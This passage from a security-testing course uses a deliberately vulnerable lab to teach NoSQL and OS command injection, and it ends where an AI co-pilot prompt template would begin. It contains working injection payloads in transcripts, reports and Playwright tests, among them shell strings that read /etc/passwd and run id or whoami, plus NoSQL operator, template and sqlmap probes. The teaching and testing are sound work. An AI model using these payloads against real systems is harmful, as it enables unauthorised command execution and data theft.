7. **Errors:** a `500` with `Unsupported operator`, `CastError`, `BSON` or a stack trace proves the value reached the engine.

| Context | Probe | Vulnerability signal | Safe response |
|---|---|---|---|
| Login (`email` + `password`) | `"password": {"$ne": null}` | successful login without a password | `400` (schema) or a generic `401` |
| Search | `"email": {"$regex": "^b"}` | more results than equality | `400` |
| Enum filter | `"status": {"$in": ["a","b"]}` | results from several statuses | `400` (strict enum) |
| Query string | `?email[$ne]=x` | results for a non-existent value | `400` or zero results |
| Body root | `{"$or": [{}]}`, `{"tier": "gold"}` | results or a `500` | `400` |

::: warning 🕵️ Tester's Eye: Look for `findOne(req.body)`
In code review, NoSQL Injection shows up in a second: any `find`, `findOne`, `updateOne`, `aggregate` call that receives `req.body`, `req.query` or one of their properties **without** a validation schema in front of it. Also look for hand-made "cleaning", such as deleting keys that start with `$`: it usually forgets nested objects, arrays or keys with dots (`"profile.tier"`). The correct fix is a schema that states what **is** allowed (type, length, format), not a list of what is forbidden.
:::

### 5.5 The report

::: warning 🐞 QualiAdept Vulnerability Report
**FP-SEC-502 – NoSQL operator injection in `POST /api/v1/customers/search`: the request body is used as the filter and an analyst reads the customers of all tenants**

| Field | Value |
|---|---|
| Classification | OWASP A03:2021 / A05:2025 Injection · CWE-943 Improper Neutralization of Special Elements in Data Query Logic · WSTG-INPV-05.6 Testing for NoSQL Injection · A01 impact (cross-tenant access) · additionally CWE-209 (internal message and stack trace in the `500` response) |
| Severity | **7.1 High** · `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:N/VA:N/SC:N/SI:N/SA:N` |
| Proposed priority | P1 – contact data of other organisations' customers, a single request |
| Environment | FinPulse 1.0.0 local, `FINPULSE_MODE=vulnerable`, `http://localhost:3000`; curl 8.x, jq 1.7 |
| Account used | `tenantA_user` (alice@alpha.finpulse.test, Org Alpha, analyst) |

**Steps to reproduce:**

1. Log in as Alice and keep the token.
2. `POST /api/v1/customers/search` with `{"email":"billing@contoso.example"}`: one result, `cus-a-01` (baseline).
3. The same endpoint with `{"email":{"$ne":null}}`: 8 results, including `cus-b-01`, `cus-b-02`, `cus-b-03` (`tenantId: t-beta`).
4. `{"email":{"$regex":"^b"}}`: 2 results (contrast with equality: the `$regex` operator is evaluated).
5. `{"tier":"gold"}`: 3 results, including `cus-b-01` (filter field chosen by the client).
6. `{"$where":"true"}`: `500` with `"message": "Unsupported operator $where"` and the `stack` field.

**Expected result:** any body that does not have exactly one `email` field of type string is rejected with `400`; results are always limited to the user's tenant; errors do not expose internal details.

**Actual result:** the request body is passed unchanged to the query engine; operators (`$ne`, `$regex`) and arbitrary fields are accepted, and the results include Org Beta customers.

**Impact:** any authenticated user can enumerate the customers (e-mail, name, tier) of every FinPulse organisation and rebuild values character by character through `$regex`. On a MongoDB with server-side JavaScript enabled, the same path could allow code evaluation (`$where`); this was not attempted.

**Remediation recommendation:**
1. Server-side schema validation before any data access: `email` string, 1–254 characters (ideally e-mail format), no other field accepted.
2. Build the filter explicitly from validated values (`{ tenantId: req.user.tenantId, email }`), never from the received object.
3. The tenant filter always applied on the server, whatever the body.
4. Generic errors with a `correlationId`, without `stack` and without the engine's message.
5. Configuration: server-side JavaScript disabled in MongoDB; in Express, the "simple" query string parser.

**Retest:** in `FINPULSE_MODE=secure`, the legitimate request returns `cus-a-01` and all others receive `400 email must be a string`; the NoSQL tests in `injection.spec.ts` pass in the `secure` project → **fixed (verified)** (the `security-gates` run https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329083).
:::

## Chapter 6: OS Command Injection — When the Application Talks to the Shell 🖥️

::: info 🧠 Perspective
Many business applications have, somewhere, a function that "calls a program": converting a report to PDF, resizing an image, a diagnostic `ping`, archiving files. If the command line is built as text and handed to a **shell**, the user can add their own commands. This is the most serious form of injection: the interpreter is no longer the database but the operating system, with all the rights of the application's process.
:::

::: danger ⚖️ Authorised environments only
In the FinPulse lab, the shell behind `POST /api/v1/exports` is **simulated** (`lab/src/shell.js`): the module starts no process; it interprets in memory a small command language (`convert`, `id`, `whoami`, `uname`, `cat` on a few fake files, `sleep`) and the shell operators. The "/etc/passwd" content you will see is fixed text in the code. On a real system, even an authorised one, you do not read system files: you use probes without side effects (`sleep`, an `echo` with a unique marker) and stop at the proof.
:::

### 6.1 How it happens: text handed to a shell

The vulnerable code in the lab looks exactly like it does in real applications:

```javascript
// VULNERABLE: filename and format concatenated into a shell command line
const command = `convert --format ${format} --out /exports/${filename}.${format}`;
const r = await shell.run(command, { rows });
return res.json({ status: 'ok', command, output: r.output, exitCode: r.exitCode });
```

The real equivalent in Node.js is `child_process.exec(command)` (which starts `/bin/sh -c "…"`), in Python `subprocess.run(cmd, shell=True)` or `os.system(cmd)`, in Java `Runtime.exec(new String[]{"sh", "-c", cmd})`, in PHP `system()` or `shell_exec()`. They all have something in common: the shell receives **a single string** and decides on its own where one command ends and the next begins. The characters that make this split are the shell metacharacters.

![Fig. 12 — Shell metacharacters: how a file name turns into several commands](/images/sessions/security-testing-owasp/sec_s5_en/fig12_shell_metachars.png)
<span class="image-caption">**Fig. 12** — Shell metacharacters: how a file name turns into several commands:</span>

- `;` and newline: separate commands; the second one runs anyway.
- `&&` / `||`: the second command runs if the first succeeds or fails, respectively.
- `|`: the output of the first command becomes the input of the second.
- `$( … )` and `` ` … ` ``: **command substitution**, the result of one command is pasted into the text of another, even in the middle of a word.
- `#`: a comment until the end of the line; it "cuts off" the `.csv` suffix added by the application, like `--` in SQL.
- `&`, `>`, `<`: background execution and redirections.
- **The takeaway:** if a single character from this list passes unfiltered into a command line, your value can become a command.

### 6.2 Lab: the transaction export

::: info 🧪 FinPulse Lab: command injection in `filename`, vulnerable mode
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d '{"format":"csv","filename":"report"}'
HTTP 200

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
convert --format csv --out /exports/report.csv
convert: exported 20 transactions to /exports/report.csv (format=csv)

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d '{"format":"csv","filename":"report; id #"}'
HTTP 200

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
convert --format csv --out /exports/report; id #.csv
convert: exported 20 transactions to /exports/report (format=csv)
uid=1000(finpulse) gid=1000(finpulse) groups=1000(finpulse)

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d \
  '{"format":"csv","filename":"report$(whoami)"}'
HTTP 200

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
convert --format csv --out /exports/report$(whoami).csv
convert: exported 20 transactions to /exports/reportfinpulse.csv (format=csv)

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d \
  '{"format":"csv","filename":"report | cat /etc/passwd #"}'
HTTP 200

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
convert --format csv --out /exports/report | cat /etc/passwd #.csv
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
finpulse:x:1000:1000:FinPulse Lab:/app:/bin/sh

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d \
  '{"format":"csv","filename":"report && uname -a #"}'
HTTP 200

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
convert --format csv --out /exports/report && uname -a #.csv
convert: exported 20 transactions to /exports/report (format=csv)
Linux finpulse-lab 6.8.0-lab #1 SMP x86_64 GNU/Linux

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w \
  "HTTP %{http_code} time=%{time_total}s\n" -X POST \
  "http://localhost:3000/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d \
  '{"format":"csv","filename":"report; sleep 2 #"}'
HTTP 200 time=2.003107s

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
convert --format csv --out /exports/report; sleep 2 #.csv
convert: exported 20 transactions to /exports/report (format=csv)
```

What you read in the transcript:

- **Baseline:** `filename: "report"` produces the command `convert --format csv --out /exports/report.csv` and the message `exported 20 transactions`. The fact that **the response contains the command line** is already an information-disclosure finding: you learned the program, its options and the server path without any payload.
- **`report; id #`:** after the normal export, `uid=1000(finpulse) …` appears. The `;` separator started a new command and `#` turned `.csv` into a comment (notice that the export wrote to `/exports/report`, without an extension).
- **`report$(whoami)`:** no extra line, but the file became `/exports/reportfinpulse.csv`. Command substitution ran **inside** the file name. It is the most discreet probe: the result shows up only where the application reflects the file name.
- **`report | cat /etc/passwd #`:** the output of `convert` was piped into the second command, and the response contains only the file content (fake, in the lab). On a real system this would be an arbitrary file read, exactly what you do **not** do.
- **`report && uname -a #`:** the second command runs because the first one succeeded.
- **`report; sleep 2 #`:** the response arrives after roughly two seconds (`time=2.01…s`), although the content is identical to the baseline. This is the **blind** proof: it works even if the application displayed nothing of the command's output.
:::

### 6.3 Detection channels: see, wait or listen

In real applications the command output almost never reaches the response. That is why the tester must know all four channels through which an injection can be observed.

![Fig. 13 — Command injection detection channels](/images/sessions/security-testing-owasp/sec_s5_en/fig13_detection_channels.png)
<span class="image-caption">**Fig. 13** — Command injection detection channels:</span>

- **In-band:** the command output appears in the response (`uid=1000…`). The clearest, the rarest.
- **Error-based:** the broken command produces a different message or a different exit code (`exitCode`, `sh: 1: …: not found`).
- **Time-based:** `sleep N` delays the response by N seconds. Repeat with `sleep 0`, `sleep 2`, `sleep 4`, three times each: a delay that grows **in proportion** to N is not a network coincidence.
- **Out-of-band (OOB):** the command contacts a server controlled by the tester (usually a DNS lookup of a unique domain, as Burp Collaborator does). It is used only with explicit consent, because data leaves the client's network.
- **The takeaway:** the channel you choose does not change the vulnerability, only the proof. Choose the least invasive one that produces a clear signal.

The time-based probe deserves special attention, because it is the most used and the easiest to misinterpret. A single slow request proves nothing: the server may be busy. The QualiAdept rule: **three repetitions, three values, a linear relation**, plus a control request with the same payload against secure mode. The table in the report shows, for example, `sleep 0` → 0.01 s, `sleep 2` → 2.01 s, `sleep 4` → 4.01 s.

> 💡 Did you know? Separators differ between systems. On Windows (`cmd.exe`) `&`, `&&`, `|`, `||` work but `;` and `$( )` do not; in PowerShell, `;` works. When you do not know what the server runs on, the time probe has variants for both (`sleep 2` / `ping -n 3 127.0.0.1`), and the difference in behaviour also tells you the operating system.

### 6.4 The fix: no shell, separate arguments and an allowlist

The correct order of fixes, from best to last resort:

1. **Don't call an external program** if a library exists: CSV generation, image resizing and archiving have native libraries in every language.
2. **If you must call a program, don't use the shell.** The program and its arguments are passed as a **list**, and the operating system hands them to the program exactly as they are, without interpreting metacharacters: `execFile('convert', ['--format', format, '--out', path])` in Node.js, `subprocess.run(['convert', …])` without `shell=True` in Python, `ProcessBuilder` with separate arguments in Java.
3. **Validate the values with an allowlist** even without a shell: the format from a closed list (`csv`, `xlsx`, `pdf`), the file name with a strict expression, or better still generated by the server.
4. **Watch out for argument injection** (CWE-88): without a shell, `;` does nothing any more, but a value starting with `-` can become an **option** of the program (`--out /another/place`). Separate options from values with `--` and validate that values do not start with `-`.
5. **Escaping** (`shell-quote`, `escapeshellarg`) is the last resort, not the first: it depends on the shell, the operating system and the context, and its history is full of bypasses.

The secure code in the lab applies point 3 (and no longer returns the command in the response):

```javascript
if (typeof format !== 'string' || !['csv', 'xlsx', 'pdf'].includes(format)) return badRequest(res, 'Invalid format');
if (typeof filename !== 'string' || !/^[A-Za-z0-9_-]{1,40}$/.test(filename)) return badRequest(res, 'Invalid filename');
return res.json({ status: 'ok', file: `/exports/${filename}.${format}`, rows, generatedAt: new Date().toISOString() });
```

::: info 🧪 FinPulse Lab: command injection, secure mode
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d '{"format":"csv","filename":"report"}'
HTTP 200

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
/exports/report.csv

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d '{"format":"csv","filename":"report; id #"}'
HTTP 400

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
bad_request
Invalid filename

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d \
  '{"format":"csv","filename":"report$(whoami)"}'
HTTP 400

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
bad_request
Invalid filename

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d \
  '{"format":"csv","filename":"report | cat /etc/passwd #"}'
HTTP 400

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
bad_request
Invalid filename

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d \
  '{"format":"csv","filename":"report && uname -a #"}'
HTTP 400

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
bad_request
Invalid filename

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w \
  "HTTP %{http_code} time=%{time_total}s\n" -X POST \
  "http://localhost:3001/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H \
  'Content-Type: application/json' -d \
  '{"format":"csv","filename":"report; sleep 2 #"}'
HTTP 400 time=0.001070s

qa@finpulse-lab:~$ jq -r \
  '.command // .file // .error, .output // .message // empty' /tmp/fp.json
bad_request
Invalid filename
```

- The legitimate export works, and the response contains only the file path: no `command`, no `output`.
- Every payload receives `400 Invalid filename`, including the one with `sleep 2`, which answers in a few milliseconds (`time=0.0…s`). The timing comparison with vulnerable mode is itself retest evidence.
:::

![Photo 5 — The lever frame in a pointsman's hut at Wootton](/images/sessions/security-testing-owasp/photos/sec_s5_levers.jpg)
<span class="image-caption">**Photo 5** — The lever frame in a railway pointsman's hut. Each lever does one single thing, defined in advance and mechanically interlocked with the others; the operator cannot "write" a new manoeuvre. A process call with separate arguments and an allowlist of values works the same way: the user chooses from a fixed set of actions and does not compose commands. Source: LetThereBeLemons, Wikimedia Commons, licence CC BY-SA 4.0 (https://commons.wikimedia.org/wiki/File:Lever_Frame_in_Wootton_Pointsman%27s_Hut.jpg).</span>

::: warning 🕵️ Tester's Eye: Where shell calls hide
Command injection rarely appears in the main forms and often in the "secondary" functions: exports, document conversion, thumbnail generation, connectivity checks ("test the SMTP connection"), imports of archived files, integration webhooks. When you receive the feature list of an application, ask the team: "which of these call an external program?". In code review, look for `exec(`, `execSync(`, `spawn(` with `shell: true`, `shell=True`, `os.system`, `Runtime.exec`, `system(`, `popen(` and follow where the arguments come from. And when you see a command line, an exit code or a message like `sh: 1:` in a response, you have already found a lead.
:::

### 6.5 The report

::: warning 🐞 QualiAdept Vulnerability Report
**FP-SEC-503 – OS command injection in the `filename` (and `format`) parameter of `POST /api/v1/exports`: arbitrary commands executed with the service's rights**

| Field | Value |
|---|---|
| Classification | OWASP A03:2021 / A05:2025 Injection · CWE-78 Improper Neutralization of Special Elements used in an OS Command · CWE-88 Argument Injection (`format`) · WSTG-INPV-12 Testing for Command Injection · additionally CWE-209 (the command line and its output in the response) |
| Severity | **8.7 High** · `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N` |
| Proposed priority | P0 – command execution on the server by any authenticated user |
| Environment | FinPulse 1.0.0 local, `FINPULSE_MODE=vulnerable`, `http://localhost:3000` (shell simulated by the lab); curl 8.x, jq 1.7 |
| Account used | `tenantA_user` (alice@alpha.finpulse.test, Org Alpha, analyst) |

**Steps to reproduce:**

1. Log in as Alice and keep the token.
2. `POST /api/v1/exports` with `{"format":"csv","filename":"report"}`: `200`; the response contains `command: "convert --format csv --out /exports/report.csv"` (baseline and disclosure).
3. `{"format":"csv","filename":"report; id #"}`: `200`; `output` contains `uid=1000(finpulse) gid=1000(finpulse) groups=1000(finpulse)`.
4. `{"format":"csv","filename":"report$(whoami)"}`: the reported file becomes `/exports/reportfinpulse.csv` (command substitution).
5. `{"format":"csv","filename":"report; sleep 2 #"}`: the response arrives after ~2 s, compared with ~0.01 s for the baseline (repeated three times; with `sleep 4`, ~4 s).

**Expected result:** `filename` accepted only if it matches `^[A-Za-z0-9_-]{1,40}$`, `format` only from `csv`/`xlsx`/`pdf`; anything else → `400`; the response does not contain the command line or its output; the external program, if any, is called without a shell.

**Actual result:** both values are concatenated into a command line interpreted by the shell; the `;`, `&&`, `|` operators and `$( )` substitution are executed; the command line and its output are returned to the client.

**Impact:** any authenticated user can execute commands on the server with the rights of the `finpulse` account: reading configuration and secrets (in the lab, the simulated `.env` file contains the database password and the JWT key), modifying files, pivoting into the internal network. The test was limited to `id`, `whoami`, `uname` and `sleep`, on the simulated shell.

**Remediation recommendation:**
1. Generate the export with a library, without an external program; if the program is needed, call it without a shell (`execFile` with an argument list) and put `--` before the values.
2. An allowlist for `format` and a strict expression for `filename`; ideally, the file name generated by the server (for example `export-<uuid>.csv`).
3. No `command`, `output` or `exitCode` in the response; generic errors with a `correlationId`.
4. Defence in depth: the process runs as an unprivileged user, in a container with a read-only file system and no outbound network access.

**Retest:** in `FINPULSE_MODE=secure`, the legitimate export returns only `file`, every payload receives `400 Invalid filename` in under 0.1 s; the command injection tests in `injection.spec.ts` and the timing and `format` tests of the `mission-injection-fuzz.spec.ts` mission pass in the `secure` project → **fixed (verified)** (the `security-gates` run https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329083).
:::

> 💡 Did you know? The CVSS vector uses `VI:H/VA:H` even though in the lab you ran only read commands: with command execution, the ability to modify and stop the system follows directly from what you demonstrated (you run any command with the service's rights), not from an assumption. State explicitly in the report that the shell is simulated in the lab and that, on a real system, the score would be confirmed with the team.

## Chapter 7: Other Injections and Automated Tools 🧰

::: info 🧠 Perspective
SQL, NoSQL and the shell are the most frequent sinks, but not the only ones. Any interpreter that receives text and executes it can be a sink: a template engine, an LDAP directory, an XML parser, an HTTP header, a log file, even the spreadsheet in which the user opens your export. The method stays the same (context → probe → difference); only the syntax changes.
:::

### 7.1 The extended family: how to recognise it and which probe to use

| Injection | Sink | Detection probe (non-destructive) | Signal | CWE · WSTG |
|---|---|---|---|---|
| **Server-Side Template Injection** (SSTI) | template engine (Jinja2, Twig, Freemarker, Handlebars) | `{{7*7}}`, `${7*7}`, `<%= 7*7 %>` in fields that appear in e-mails or PDFs | the response contains `49` instead of the expression | CWE-1336 · WSTG-INPV-18 |
| **LDAP Injection** | directory (Active Directory, OpenLDAP) | `*`, `)(cn=*`, `*)(uid=*` in user searches | more results than the exact value | CWE-90 · WSTG-INPV-06 |
| **XPath / XQuery** | XML documents | `' or '1'='1`, `count(/*)` | boolean contrast, as with SQL | CWE-643 · WSTG-INPV-09 |
| **CRLF / header injection** | HTTP headers, redirects | `%0d%0aX-Test:%20qa` in a parameter reflected into a header | a new header in the response | CWE-93, CWE-113 · WSTG-INPV-15 |
| **Log injection** | log files, SIEM | `%0a` followed by a fake log line | a new, forged line in the log | CWE-117 |
| **CSV / formula injection** | the user's spreadsheet | `=1+1`, `+1+1`, `@SUM(1,1)` in a description that ends up in the export | the cell shows `2` when opened | CWE-1236 |
| **Expression Language / OGNL** | Java frameworks (Spring, Struts) | `${7*7}`, `#{7*7}` | `49` in the response | CWE-917 |
| **Raw ORM / HQL** | "raw" queries in an ORM | the same SQL probes | the same signals as SQL | CWE-89, CWE-564 |

Two of them deserve special attention for FinPulse:

- **CSV injection** is directly related to the export function from Chapter 6. If a transaction description starts with `=`, `+`, `-` or `@` and reaches the CSV unchanged, Excel or LibreOffice will interpret it as a **formula** when the accountant opens the file. The probe is harmless (`=1+1`), but the real impact can be a formula that sends data to an external server. The standard fix: prefix dangerous values with a single quote and quote the fields, following OWASP CSV Injection.
- **SSTI** appears in "personalisation" features: e-mail templates, notes on invoices, the name displayed in a PDF. The `{{7*7}}` probe is perfect for a tester: if you see `49`, you have the proof; you need nothing more. Expressions that read internal objects or execute commands are for penetration testers, with consent.

> 💡 Did you know? The polyglot probe `${{<%[%'"}}%\` was popularised by James Kettle (PortSwigger) in his 2015 research on SSTI: it contains the opening syntax of most template engines, and the error it produces often tells you **which** engine runs on the server. For a tester the first step is not exploitation but identifying the engine.

### 7.2 sqlmap: automated detection, with a hand on the brake

**sqlmap** is the reference open-source tool for SQL Injection. For a tester it is useful in two situations: it quickly confirms a manual suspicion, and at retest time it checks that none of the known techniques work any more. It is also dangerous: at high risk levels it sends payloads that can modify data (for example, an `OR` injected into an `UPDATE` statement updates every row).

A detection run against the lab, with minimal settings:

```bash
# ⚖️ ONLY against the local lab. Boolean detection, minimal risk, no data extraction.
TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')
sqlmap -u "http://localhost:3000/api/v1/transactions?status=completed" \
  -H "Authorization: Bearer $TOKEN" \
  -p status --technique=B --level=1 --risk=1 --batch --flush-session
```

| Option | Why |
|---|---|
| `-p status` | tests a single parameter, the suspected one; not "everything it finds" |
| `--technique=B` | boolean-based blind only, the same technique you applied manually in 3.3 |
| `--level=1 --risk=1` | the fewest payloads, no `OR` on dangerous statements and no heavy queries |
| `--batch` | answers questions with the defaults; use it only after you have read what it asks |
| `--flush-session` | ignores results saved by earlier runs, so the retest is real |

What you do **not** use: `--dump`, `--dump-all`, `--passwords`, `--os-shell`, `--sql-shell`, `--file-read`, `--risk=3`. The expected result in vulnerable mode is a message such as `parameter 'status' appears to be 'AND boolean-based blind' injectable`; in secure mode, `parameter 'status' does not seem to be injectable` (sqlmap is not part of the lab's CI runs and the exact wording of its messages differs between versions: run it yourself, against the lab, and keep the output as an annex). Your report remains the manual one: sqlmap is a confirmation, not evidence the team can reproduce without the tool.

### 7.3 OWASP ZAP and Burp: active scanning

In Session 2 you used the ZAP **baseline**, a passive scanner. For injections there is **active scanning** (Active Scan in ZAP, Scanner in Burp Professional), which sends payloads to every discovered parameter. The relevant rules in ZAP are "SQL Injection" (with variants for SQLite, MySQL, PostgreSQL etc.), "NoSQL Injection – MongoDB", "Remote OS Command Injection" and "Server Side Template Injection".

Practical rules for active scanning:

- **Only against the lab or a dedicated environment**, with test data and the team's written consent; never against production.
- **Context and user defined**: an unauthenticated scanner sees only the login page; one authenticated as admin may press destructive buttons ("delete", "reset"). Use a test account with minimal rights.
- **Exclude dangerous routes** (logout, delete, reset, payments) from the scan policy.
- **Every alert is confirmed manually.** Scanners find patterns quickly and miss contexts: an `ORDER BY` without visible errors or a JSON field that must be an object.
- **Burp Intruder** (or Turbo Intruder) is the "semi-manual" alternative: you choose the parameter and the list of probes, the tool only sends them and shows you the differences in status, length and time, exactly the matrix in Fig. 8.

::: warning 🕵️ Tester's Eye: The tool finds, the tester proves
A report that says "ZAP reported SQL Injection High" is not a vulnerability report; it is an alert to confirm. Once the tool has shown you the parameter, repeat manually the three requests that matter (baseline, true probe, false probe) and put them in the report. The developer must be able to reproduce the problem with `curl`, not with your Burp licence.
:::

## Chapter 8: The Test Matrix, Automation and the AI Co-pilot ⚙️

### 8.1 The session's test matrix (WSTG)

| ID | What you check | How | WSTG | Expected result (secure) |
|---|---|---|---|---|
| INJ-01 | A quote in string parameters does not cause errors | `'`, `''` on `search`, `status` | WSTG-INPV-05 | `200` with zero results or `400`; never `500` |
| INJ-02 | The boolean contrast does not change the results | `AND '1'='1` / `AND '1'='2` | WSTG-INPV-05 | both `400` or identical results |
| INJ-03 | `OR '1'='1` does not return rows of another tenant | `status=x' OR '1'='1&limit=100` | WSTG-INPV-05, WSTG-ATHZ-02 | `400 Invalid status`; no `t-beta` |
| INJ-04 | `ORDER BY` accepts only allowlisted columns | `sort=(CASE WHEN …)`, `sort=nonexistent` | WSTG-INPV-05 | `400 Invalid sort column` |
| INJ-05 | `order`, `limit`, `page` have a type and a range | `order=asc,id`, `limit=abc`, `page=-1` | WSTG-INPV-05 | `400` with a generic message |
| INJ-06 | Errors do not contain the query or the database message | all the probes above | WSTG-ERRH-01 | no `sql`, `SQLITE`, `stack` |
| INJ-07 | The customer search accepts only a string `email` | `{"$ne":null}`, `{"$regex":"^b"}`, arrays, numbers | WSTG-INPV-05.6 | `400 email must be a string` |
| INJ-08 | Foreign fields and root-level operators are rejected | `{"tier":"gold"}`, `{"$or":[{}]}` | WSTG-INPV-05.6 | `400` |
| INJ-09 | Search results are limited to the tenant | searching for the e-mail of a Beta customer | WSTG-ATHZ-02 | zero results |
| INJ-10 | `filename` does not accept shell metacharacters | `; id #`, `$(whoami)`, `\| …`, `&& …`, `` `…` `` | WSTG-INPV-12 | `400 Invalid filename` |
| INJ-11 | No input-controlled delay | `; sleep 2 #` vs. baseline, 3 times | WSTG-INPV-12 | `400` in < 1 s |
| INJ-12 | `format` from an allowlist; no argument injection | `format=csv --out /exports/../x` | WSTG-INPV-12 | `400 Invalid format` |
| INJ-13 | The export response does not disclose the command line | legitimate export | WSTG-ERRH-01 | no `command`, `output`, `exitCode` |
| INJ-14 | Legitimate data with special characters works | `search=O'Brien`, `50%`, `Ș` | — (functional) | `200`, correct results |

### 8.2 The session's Playwright suite

The lab's `security-tests/tests/s5/injection.spec.ts` file covers rows INJ-01…INJ-13 with exact tests (status **and** body). Two of them, exactly as they are in the suite:

```typescript
test("SQLi: status=x' OR '1'='1 is rejected and never returns another tenant", async ({ lab, request, labMode }) => {
  knownVulnerability(labMode, 'A03 SQL injection (status) → cross-tenant data');
  const r = await request.get(`/api/v1/transactions?limit=100&status=${encodeURIComponent("x' OR '1'='1")}`, { headers: await lab.as(USERS.alice) });
  expect(r.status()).toBe(400);
  expect(await r.json()).toEqual({ error: 'bad_request', message: 'Invalid status' });
});
```

```typescript
for (const filename of ['report; id #', 'report && whoami #', 'report$(id)', 'report`uname -a`', 'report | cat /etc/passwd #']) {
  test(`command injection in filename "${filename}" → 400`, async ({ lab, request, labMode }) => {
    knownVulnerability(labMode, 'A03 OS command injection (simulated shell)');
    const r = await request.post('/api/v1/exports', { headers: await lab.as(USERS.alice), data: { format: 'csv', filename } });
    expect(r.status()).toBe(400);
    expect(await r.json()).toEqual({ error: 'bad_request', message: 'Invalid filename' });
  });
}
```

Notice the pattern for command injection: a **list of payloads** and a `for` loop that generates one test for each. When a developer "fixes" only `;`, the tests for `&&`, `$( )` and `` ` `` stay red and show exactly what is missing. Tests with `knownVulnerability(labMode, …)` are marked "expected to fail" in the `vulnerable` project and must pass in the `secure` project.

![Fig. 14 — Table-driven detection fuzzing: parameters × probes × oracle](/images/sessions/security-testing-owasp/sec_s5_en/fig14_fuzz_matrix.png)
<span class="image-caption">**Fig. 14** — Table-driven detection fuzzing: parameters × probes × oracle:</span>

- **The rows:** the six parameters of `/transactions` (`search`, `status`, `sort`, `order`, `page`, `limit`).
- **The columns:** ten probes (`'`, `''`, `"`, `x' OR '1'='1`, `1 AND 1=1`, `(SELECT 1)`, `-1`, `abc`, `%`, `\`), i.e. 60 requests per route.
- **The oracle**, applied to every cell: status `< 500`, no database message (`SQLITE`, `syntax`, `no such column`), no row with another `tenantId`.
- **In vulnerable**, red cells appear on all six parameters; **in secure**, all are green (legitimate `200` or generic `400`).
- **The takeaway:** you do not check that one particular payload "no longer works"; you check a **property** of the response, for any input. That is the difference between a regression test and a safety net.

The fuzzer in the figure is the reference solution of the practical mission (9.16), and the full code is in the Appendix. Running it, as in the previous sessions:

```bash
cd security-tests
npx playwright test tests/s5 --project=secure        # all green
npx playwright test tests/s5 --project=vulnerable    # findings show as "expected to fail"
```

> 💡 Did you know? A good oracle is worth more than a long list of payloads. Public lists (for example those in SecLists or PayloadsAllTheThings) have thousands of entries, but without a clear rule about what a "wrong response" is they produce only noise. Ten probes chosen by context and three oracle rules find the same vulnerabilities in a few seconds.

### 8.3 The AI co-pilot for injections

::: info 🤖 AI Co-pilot – prompt + guardrails
AI is useful for **reading code** (where does a parameter end up?), for proposing probes for an unusual context and for generating skeletons of table-driven tests. It is dangerous when you ask it for "exploitation" payloads, when you send it proprietary code without approval, or when you accept its claims about a database engine without checking them.

**Prompt template:**

